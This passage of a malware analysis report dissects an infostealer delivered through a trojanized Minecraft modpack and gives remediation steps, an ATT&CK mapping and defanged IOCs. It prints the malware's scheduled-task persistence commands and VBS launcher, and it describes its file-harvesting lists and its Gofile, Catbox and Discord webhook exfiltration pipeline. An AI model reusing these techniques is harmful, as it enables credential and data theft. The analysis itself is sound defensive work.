<p class="fnames">Function: <code>R3oYgR</code></p>

When elevated:
1. Checks whether Scheduled Task `MicrosoftEdgeUpdateTaskMachineCore` already exists (`schtasks /Query /TN "MicrosoftEdgeUpdateTaskMachineCore"`).
2. Creates `%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\`.
3. Copies itself to `%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\MicrosoftEdgeUpdate.exe`.
4. Drops `%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\MicrosoftEdgeUpdate.vbs`:
   ```vbscript
   Set WshShell = CreateObject("WScript.Shell")
   WshShell.Run """%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\MicrosoftEdgeUpdate.exe""", 0, False
   ```
5. Registers a `HIGHEST`-privilege logon task:
   ```cmd
   schtasks /Create /TN "MicrosoftEdgeUpdateTaskMachineCore" /TR "wscript.exe \"%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\MicrosoftEdgeUpdate.vbs\"" /SC ONLOGON /RL HIGHEST /F
   ```

### 6.9 Recursive Personal & Developer File Exfiltration

<p class="fnames">Functions: <code>D2bW1ru</code>, <code>JZ4m_C</code></p>

Recursively walks `Desktop`, `Documents`, `Downloads`, `Pictures`, `Music`, and `Videos` up to **depth 3** (skipping `node_modules` and dotfiles except `.env*`), harvesting **76+ extensions**:
* **Documents:** `.txt, .pdf, .doc, .docx, .xls, .xlsx, .ppt, .pptx, .csv, .rtf, .odt, .md`
* **Configs, Secrets & Databases:** `.env*`, `.json, .yaml, .yml, .toml, .ini, .conf, .config, .xml, .properties, .cfg, .log, .sql, .db, .db3, .sqlite, .sqlite3, .mdb, .accdb`
* **Keys, Certs, VPN, RDP & Wallets:** `.pem, .ppk, .key, .crt, .pub, .pfx, .asc, .ovpn, .rdp, .ssh, .wallet, .dat, .backup, .keystore, .seed`
* **Archives & Browser State:** `.zip, .rar, .7z, .tar, .gz, .bz2, .xz, .bak, .cookie, .session, .localstorage, .indexeddb, .ldb`
* **Source Code:** `.js, .ts, .py, .php, .go, .sh, .ps1, .bat, .cs, .cpp, .c, .java, .rb`
* **Images:** `.png, .jpg, .jpeg, .webp, .svg, .ico, .bmp, .tiff`

Size caps: **<= 5 MB** for images, **<= 200 KB** for all other files. Collected files are packaged into `<8hex>.fix`, uploaded to Gofile/Catbox, posted to the webhook, and followed by writing `%TEMP%\msedgeupdate<4hex>.log` (`"x"`).

### 6.10 Exfiltration Infrastructure & 4-Webhook Routing

<p class="fnames">Functions: <code>AkUwZY0</code>, <code>WMduY8H</code>, <code>W8699v_</code></p>

Large archives (`<8hex>.fix` containing crypto wallets or personal files) exceed Discord's attachment limits, so Stage 2 uses a two-tier upload pipeline before sending download links to Discord:

1. **Primary File Host (Gofile, `AkUwZY0`):**
   * Queries `GET hxxps://api.gofile[.]io/servers` and selects the first available server (`serversAllZone[0].name`).
   * Uploads the encrypted `.fix` buffer via `multipart/form-data` to `POST hxxps://<server>.gofile[.]io/contents/uploadfile` and captures the returned `downloadPage` link.
2. **Fallback File Host (Catbox, `WMduY8H`):**
   * If Gofile fails, falls back to `POST hxxps://catbox[.]moe/user/api.php` (`reqtype=fileupload`, `fileToUpload=<8hex>.fix`, `User-Agent: Mozilla/5.0`).
3. **4-Channel Discord Webhook Architecture (`W8699v_` & `voLbWjv`):**
   Telemetry is split across **four distinct Discord Webhooks** (tokens masked with `****`):

| Role | Masked Webhook Endpoint | Routing Condition & Payload |
| :--- | :--- | :--- |
| **Webhook 1** (Live Spyware) | `hxxps://discord[.]com/api/webhooks/1543392888128405615/oPPG****pwE` | Hardcoded in `voLbWjv`: receives all-monitor PNGs (`<8hex>.png`) + HWID every **60 seconds**. |
| **Webhook 2** (Repeat Loops) | `hxxps://discord[.]com/api/webhooks/1543392861725265941/P3jH****bXZi` | Selected when `%TEMP%\msedgeupdate<4hex>.log` exists (subsequent 10-min cycles) or `execPath` includes `Microsoft\Windows\EdgeUpdate`. |
| **Webhook 3** (Initial Hit) | `hxxps://discord[.]com/api/webhooks/1543392834877657249/nhPi****SkiA` | Default on first run: receives step logs (`step 1` to `step 7`), UAC retries, AV list, `tokens.txt`, Discord HQ Friends/Guilds embeds, `mfacodes.txt`, masterkeys JSON, `<2hex>-<user>.zip`, Google/Discord logins, and Gofile/Catbox links. |
| **Webhook 4** (`@everyone` VIP) | `hxxps://discord[.]com/api/webhooks/1543356865591644240/u5cy****UdNw` | Dedicated alert channel inside `W8699v_`: receives any message containing `@everyone` (wallet hits), and when `haswallet = true` (`trigger = true`), Step 7 mirrors personal-file links to **both** the active webhook and Webhook 4. |

All embeds use the footer `"heroes dont last"`, author icon `hxxps://i.pinimg[.]com/originals/37/1b/5f/371b****56bc.gif`, and custom animated emoji `<a:arrow:1467121267642466316>`. Checking the extracted webhooks later returned `401 Unauthorized`, indicating Discord revoked the tokens or the operator rotated them.

## 7. Incident Response & Remediation Playbook

> **Do NOT change passwords, open wallets, or log into accounts on an infected Windows PC before disconnecting it from the internet and wiping or cleaning it.** Because Stage 2 keeps **capturing every monitor**, **re-harvests on a loop**, and **backdoors Discord**, any recovery performed on the infected host will immediately leak. Perform account recovery from a separate clean device (such as a phone).

### Step 1: Isolate the Host
1. **Disconnect the Windows PC from the internet** (unplug Ethernet or disable Wi-Fi).
2. *(macOS and Linux users who imported the modpack are **not infected** due to Stage 1's `isWindows()` gate, though they should still delete the modpack and `CombinedMod-1.0.0.jar`.)*

### Step 2: Account, Wallet & Secret Recovery (From a Clean Device)
1. **Cryptocurrency (Immediate Priority):** Transfer funds out of any targeted browser extension or desktop wallet to a **brand-new wallet and seed phrase** generated on a clean device or hardware wallet. Treat any `.seed`, `.wallet`, `.keystore`, `Ledger Live`, or `Trezor Suite` local data on the PC as exposed.
2. **Discord:**
   * Change your Discord password (invalidates stolen tokens).
   * **Regenerate and invalidate your Discord 2FA backup codes** (the malware specifically searches for `discord_backup_codes.txt`).
   * Audit Authorized Apps and warn friends and servers that your account may have been used to send the same modpack.
3. **Payment Cards:** Freeze or replace any credit or debit cards saved in browsers (stored CVVs are explicitly extracted) or linked to Discord billing.
4. **Email, Google, Microsoft, Gaming & Banking Accounts:**
   * **Revoke all active sessions / "Sign out of all devices"** first (stolen cookies bypass login and 2FA).
   * Reset passwords saved across any of the 28 targeted browsers, prioritizing frequently reused passwords (`Most Passwords.txt`).
   * If your Firefox Primary Password matched any password stored in Chromium browsers, assume your Firefox vault was cracked.
5. **Developer & Work Secrets:** Rotate any API keys, `.env` secrets, SSH/TLS private keys (`.pem`, `.ppk`, `.key`, `.ssh`), `.ovpn` profiles, or sensitive database dumps (<= 200 KB) stored inside `Desktop`, `Documents`, `Downloads`, `Pictures`, `Music`, or `Videos`.

### Step 3: System Eradication
* **Recommended:** Back up only verified non-executable personal media, then perform a **clean wipe and reinstall of Windows** from installation media created on a clean machine.
* **Manual Cleanup (if a full wipe is not immediately possible):**
  1. In Task Manager (**Details** tab), terminate `MicrosoftEdgeUpdate.exe` (only if running from `%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\`), `javaw.exe` (if running from `%LOCALAPPDATA%\Java\cache\javaw\`), and `wscript.exe`.
  2. Delete the Scheduled Task from an elevated Command Prompt:
     ```cmd
     schtasks /Delete /TN "MicrosoftEdgeUpdateTaskMachineCore" /F
     ```
  3. Delete all dropped files and folders:
     * `%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\` (`MicrosoftEdgeUpdate.exe` and `MicrosoftEdgeUpdate.vbs`)
     * `%LOCALAPPDATA%\Java\cache\javaw\` (`javaw.exe` / `javaw.exe.part`)
     * `%USERPROFILE%\.cache\pkg\386e7a520b143aa7b6fa1a28a0237391a938bbedd0b245733a3da3a215026a3f\`
     * `%TEMP%\msedgeupdate*.log`
     * The Minecraft instance containing `Democracy ModPack 3.9.2.mrpack`, `mods\CombinedMod-1.0.0.jar`, `config\combined_config.json`, and `config\democracy.json`
  4. **Completely reinstall Discord:** Uninstall Discord (and any variants such as Canary, PTB, Vesktop, Vencord, or Lightcord), manually delete `%LOCALAPPDATA%\Discord` and `%APPDATA%\discord` (plus variant directories) to wipe the backdoored `discord_desktop_core\index.js`, and install a fresh copy from Discord's official site.
  5. Run an offline antivirus scan (such as Microsoft Defender Offline) before reconnecting to the network.

---

## Appendix A: MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Observed Implementation |
| :--- | :--- | :--- | :--- |
| Initial Access | T1566.003 / T1204.002 | Spearphishing via Service / Malicious File | Hijacked Discord friend sends trojanized `.mrpack` modpack |
| Execution | T1059.001 / T1059.005 / T1059.007 | PowerShell / VBScript / JavaScript | Hidden PowerShell launch (`UpdateRunner`), VBS persistence wrapper, Node.js `pkg` payload |
| Persistence | T1053.005 | Scheduled Task | `MicrosoftEdgeUpdateTaskMachineCore` (`/SC ONLOGON /RL HIGHEST`) |
| Persistence / Cred Access | T1554 | Compromise Host Software Binary | Injects 207 KB JS backdoor into Discord `discord_desktop_core\index.js` |
| Privilege Escalation | T1134.001 | Token Impersonation/Theft | `lsass.exe` token duplication via `koffi`, once the UAC prompt loop gets a "Yes" |
| Defense Evasion | T1027 / T1036.005 / T1497.001 | Obfuscated Files / Masquerading / Sandbox Evasion | Base64+XOR URL, 4 MiB JAR padding, 74.44 MB binary (19 VT timeouts), JS Base91+zlib obfuscation, `javaw.exe` & `MicrosoftEdgeUpdate.exe` naming, gamer allowlist + sandbox checks |
| Credential Access | T1555.003 / T1539 / T1528 | Credentials from Web Browsers / Cookies / App Tokens | 28 browsers (`v10`, `v20` ABE, `nss3.dll`, Firefox master-password cracking), Discord tokens & 2FA backup codes |
| Collection | T1113 / T1005 | Screen Capture / Data from Local System | 60-second multi-monitor screenshot loop; recursive 76-extension file & 116-wallet harvest |
| Exfiltration | T1567.002 | Exfiltration to Cloud Storage / Web Service | Gofile, Catbox, and 4 Discord Webhooks |

## Appendix B: Indicators of Compromise (IOCs)

### File Hashes (SHA-256)
| Artifact | Role | Size | SHA-256 |
| :--- | :--- | :---: | :--- |
| `Democracy ModPack 3.9.2.mrpack` | Delivery archive | 134,393 B | `ff185e5c5c86112cb63b17c1752ac2e6c59741bd01a2c85ce9f14b6c85bff309` |
| `CombinedMod-1.0.0.jar` | Stage 1 Fabric downloader | 18,010 B | `774fc089dd8ed7bd0ee0b3eaddfaf39dbe3d53a880f4600611aaf4666858da89` |
| `javaw.exe` | Stage 2 Node.js/pkg stealer | 78,057,196 B | `4ddec5cb356fe2ac6e453b3ba55878238283449e97dee59746f655bbe4202aeb` |

### Host & Persistence Artifacts
* `<Minecraft Instance>\mods\CombinedMod-1.0.0.jar`
* `<Minecraft Instance>\config\combined_config.json` (blank decoy) & `config\democracy.json` (orphaned older config)
* `%LOCALAPPDATA%\Java\cache\javaw\javaw.exe` (and `javaw.exe.part`)
* `%USERPROFILE%\.cache\pkg\386e7a520b143aa7b6fa1a28a0237391a938bbedd0b245733a3da3a215026a3f\` (unpacked native `.node` addons)
* `%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\MicrosoftEdgeUpdate.exe`
* `%LOCALAPPDATA%\Microsoft\EdgeUpdate\Install\MicrosoftEdgeUpdate.vbs`
* Scheduled Task: `MicrosoftEdgeUpdateTaskMachineCore`
* Backdoored Discord loader: `%LOCALAPPDATA%\<DiscordVariant>\app-*\modules\discord_desktop_core-*\discord_desktop_core\index.js`
* Runtime lockfile: `%TEMP%\msedgeupdate[0-9a-f]{4}.log`

### Network Infrastructure (Defanged & Masked)
* **Stage 1 Active URL:** `hxxps://www.dropbox[.]com/scl/fi/0iioc****uxnaj/javaw.exe?rlkey=1f7kg****sk8p6&st=2j1h****&dl=1`
* **Stage 1 Orphaned URL (`democracy.json`):** `hxxps://www.dropbox[.]com/scl/fi/x3hgg****f90px/javaw.exe?rlkey=bi00p****q9k5f&st=wgoq****&dl=1`
* **Exfiltration File Hosts:** `hxxps://api.gofile[.]io/servers`, `hxxps://<server>.gofile[.]io/contents/uploadfile`, `hxxps://catbox[.]moe/user/api.php`
* **Discord Webhooks (tokens masked):**
  * `hxxps://discord[.]com/api/webhooks/1543392888128405615/oPPG****pwE` (60s screenshots)
  * `hxxps://discord[.]com/api/webhooks/1543392861725265941/P3jH****bXZi` (repeat-loop logs)
  * `hxxps://discord[.]com/api/webhooks/1543392834877657249/nhPi****SkiA` (initial hit logs)
  * `hxxps://discord[.]com/api/webhooks/1543356865591644240/u5cy****UdNw` (`@everyone` / wallet alerts)
* **Operator VM Whitelist IP:** `88.86.117[.]130` (paired with `C:\Users\AppOnFlySupport`)
* **Campaign Branding:** Footer `"heroes dont last"`, icon `hxxps://i.pinimg[.]com/originals/37/1b/5f/371b****56bc.gif`, emoji `<a:arrow:1467121267642466316>`.
